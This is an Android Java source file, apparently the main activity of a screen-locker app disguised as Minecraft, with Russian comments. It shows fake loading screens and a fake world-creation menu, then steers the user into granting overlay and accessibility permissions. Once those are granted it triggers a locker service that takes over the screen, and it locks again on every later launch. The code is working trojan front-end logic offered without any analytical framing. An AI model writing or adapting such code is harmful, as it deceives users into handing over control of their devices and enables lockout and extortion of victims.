package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.RelativeLayout;
import android.widget.TextView;

public class MainActivity extends Activity {
    private Handler handler = new Handler();
    private boolean isReturningFromSettings = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().setFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN, WindowManager.LayoutParams.FLAG_FULLSCREEN);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS);

        if (Settings.canDrawOverlays(this) && isAccessibilityServiceEnabled()) {
            LockerService.isLocked = true;
            handler.postDelayed(() -> {
                if (LockerService.instance != null) {
                    LockerService.instance.showLockNow();
                }
                moveTaskToBack(true);
            }, 300);
        } else {
            // СРАЗУ ЗАПУСКАЕМ ЗАГРУЗКУ ПРИ СТАРТЕ
            startInitialLoading();
        }
    }

    // Экран первоначальной загрузки
    private void startInitialLoading() {
        LinearLayout loadingLayout = new LinearLayout(this);
        loadingLayout.setOrientation(LinearLayout.VERTICAL);
        loadingLayout.setBackgroundColor(0xFF000000);
        loadingLayout.setGravity(Gravity.CENTER);
        loadingLayout.setPadding(50, 50, 50, 50);

        TextView loadingText = new TextView(this);
        loadingText.setText("Loading Minecraft... 0%");
        loadingText.setTextSize(24);
        loadingText.setTextColor(Color.WHITE);
        loadingText.setGravity(Gravity.CENTER);

        ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(50, 20, 50, 0);
        progressBar.setLayoutParams(params);

        loadingLayout.addView(loadingText);
        loadingLayout.addView(progressBar);
        setContentView(loadingLayout);

        final int[] progress = {0};

        Runnable runnable = new Runnable() {
            @Override
            public void run() {
                if (progress[0] < 100) {
                    progress[0] += 5; // Скорость загрузки
                    progressBar.setProgress(progress[0]);
                    loadingText.setText("Loading Minecraft... " + progress[0] + "%");
                    handler.postDelayed(this, 50);
                } else {
                    loadingText.setText("Done!");
                    handler.postDelayed(() -> showMainMenu(), 500);
                }
            }
        };
        handler.post(runnable);
    }

    // Главное меню с картинкой и прозрачными кнопками
    private void showMainMenu() {
        FrameLayout rootLayout = new FrameLayout(this);
        
        // 1. Слой с картинкой
        View bgView = new View(this);
        int resId = getResources().getIdentifier("bg_minecraft", "drawable", getPackageName());
        if (resId != 0) {
            bgView.setBackgroundResource(resId);
        } else {
            bgView.setBackgroundColor(0xFF3C8527);
        }
        
        rootLayout.addView(bgView, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT));

        // 2. Слой с прозрачными кнопками
        RelativeLayout buttonLayer = new RelativeLayout(this);
        RelativeLayout.LayoutParams layerParams = new RelativeLayout.LayoutParams(
                RelativeLayout.LayoutParams.MATCH_PARENT,
                RelativeLayout.LayoutParams.MATCH_PARENT);
        rootLayout.addView(buttonLayer, layerParams);

        // Кнопка Singleplayer
        Button btnSingle = new Button(this);
        btnSingle.setBackgroundColor(Color.TRANSPARENT);
        btnSingle.setText("");
        RelativeLayout.LayoutParams paramsSingle = new RelativeLayout.LayoutParams(600, 120);
        paramsSingle.addRule(RelativeLayout.CENTER_HORIZONTAL);
        paramsSingle.topMargin = 500; // Подгони под свою картинку
        btnSingle.setLayoutParams(paramsSingle);
        btnSingle.setOnClickListener(v -> showCreateWorldScreen());
        buttonLayer.addView(btnSingle);

        // Кнопка Multiplayer (Синий экран)
        Button btnMulti = new Button(this);
        btnMulti.setBackgroundColor(Color.TRANSPARENT);
        btnMulti.setText("");
        RelativeLayout.LayoutParams paramsMulti = new RelativeLayout.LayoutParams(600, 120);
        paramsMulti.addRule(RelativeLayout.CENTER_HORIZONTAL);
        paramsMulti.topMargin = 650; // Подгони под свою картинку
        btnMulti.setLayoutParams(paramsMulti);
        btnMulti.setOnClickListener(v -> showDeathScreen());
        buttonLayer.addView(btnMulti);

        setContentView(rootLayout);

        rootLayout.setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
        );
    }

    // Экран создания мира
    private void showCreateWorldScreen() {
        LinearLayout createLayout = new LinearLayout(this);
        createLayout.setOrientation(LinearLayout.VERTICAL);
        createLayout.setBackgroundColor(0xFF3C3C3C);
        createLayout.setGravity(Gravity.CENTER);
        createLayout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("Create New World");
        title.setTextSize(30);
        title.setTextColor(Color.WHITE);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 50);

        EditText worldName = new EditText(this);
        worldName.setHint("World Name");
        worldName.setTextColor(Color.WHITE);
        worldName.setHintTextColor(Color.GRAY);
        worldName.setGravity(Gravity.CENTER);
        worldName.setText("New World");
        worldName.setBackgroundColor(0xFF8B8B8B);

        Button btnCreate = new Button(this);
        btnCreate.setText("Create");
        btnCreate.setTextColor(Color.WHITE);
        btnCreate.setBackgroundColor(0xFF8B8B8B);

        Button btnBack = new Button(this);
        btnBack.setText("Back");
        btnBack.setTextColor(Color.WHITE);
        btnBack.setBackgroundColor(0xFF8B8B8B);

        createLayout.addView(title);
        createLayout.addView(worldName);
        createLayout.addView(btnCreate);
        createLayout.addView(btnBack);
        setContentView(createLayout);

        btnCreate.setOnClickListener(v -> {
            if (worldName.getText().toString().trim().isEmpty()) {
                worldName.setError("Введи название мира!");
                return;
            }
            startFakeLoading(); // Запуск загрузки мира
        });

        btnBack.setOnClickListener(v -> {
            showMainMenu();
        });
    }

    // Синий экран смерти для Multiplayer
    private void showDeathScreen() {
        LinearLayout deathLayout = new LinearLayout(this);
        deathLayout.setOrientation(LinearLayout.VERTICAL);
        deathLayout.setBackgroundColor(0xFF1E438D);
        deathLayout.setGravity(Gravity.CENTER);
        deathLayout.setPadding(50, 50, 50, 50);

        TextView deathText = new TextView(this);
        deathText.setText("You died!\n\nConnection lost.");
        deathText.setTextSize(35);
        deathText.setTextColor(Color.WHITE);
        deathText.setGravity(Gravity.CENTER);
        
        deathLayout.addView(deathText);
        setContentView(deathLayout);

        handler.postDelayed(this::showMainMenu, 5000); // Через 5 сек обратно в меню
    }

    // Загрузка при создании мира
    private void startFakeLoading() {
        LinearLayout loadingLayout = new LinearLayout(this);
        loadingLayout.setOrientation(LinearLayout.VERTICAL);
        loadingLayout.setBackgroundColor(0xFF000000);
        loadingLayout.setGravity(Gravity.CENTER);
        loadingLayout.setPadding(50, 50, 50, 50);

        TextView loadingText = new TextView(this);
        loadingText.setText("Building terrain... 0%");
        loadingText.setTextSize(24);
        loadingText.setTextColor(Color.WHITE);
        loadingText.setGravity(Gravity.CENTER);

        ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(50, 20, 50, 0);
        progressBar.setLayoutParams(params);

        loadingLayout.addView(loadingText);
        loadingLayout.addView(progressBar);
        setContentView(loadingLayout);

        final int[] progress = {0};

        Runnable runnable = new Runnable() {
            @Override
            public void run() {
                if (progress[0] < 100) {
                    progress[0] += 2; // Медленная загрузка мира
                    progressBar.setProgress(progress[0]);
                    loadingText.setText("Building terrain... " + progress[0] + "%");
                    handler.postDelayed(this, 100);
                } else {
                    loadingText.setText("Saving world...");
                    handler.postDelayed(() -> checkPermissions(), 1000);
                }
            }
        };
        handler.post(runnable);
    }

    private void checkPermissions() {
        if (!Settings.canDrawOverlays(this)) {
            isReturningFromSettings = true;
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else if (!isAccessibilityServiceEnabled()) {
            isReturningFromSettings = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else {
            activateLocker();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        
        if (isReturningFromSettings) {
            isReturningFromSettings = false;
            handler.postDelayed(() -> {
                if (!Settings.canDrawOverlays(MainActivity.this)) {
                    checkPermissions();
                } else if (!isAccessibilityServiceEnabled()) {
                    isReturningFromSettings = true;
                    startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                } else {
                    activateLocker();
                }
            }, 500);
        }
    }

    private void activateLocker() {
        LockerService.isLocked = true;
        handler.postDelayed(() -> {
            if (LockerService.instance != null) {
                LockerService.instance.showLockNow();
            }
            moveTaskToBack(true);
        }, 500);
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (enabledServices == null) return false;
        
        String[] enabled = enabledServices.split(":");
        for (String s : enabled) {
            if (s.equalsIgnoreCase(service)) return true;
        }
        return false;
    }
            }
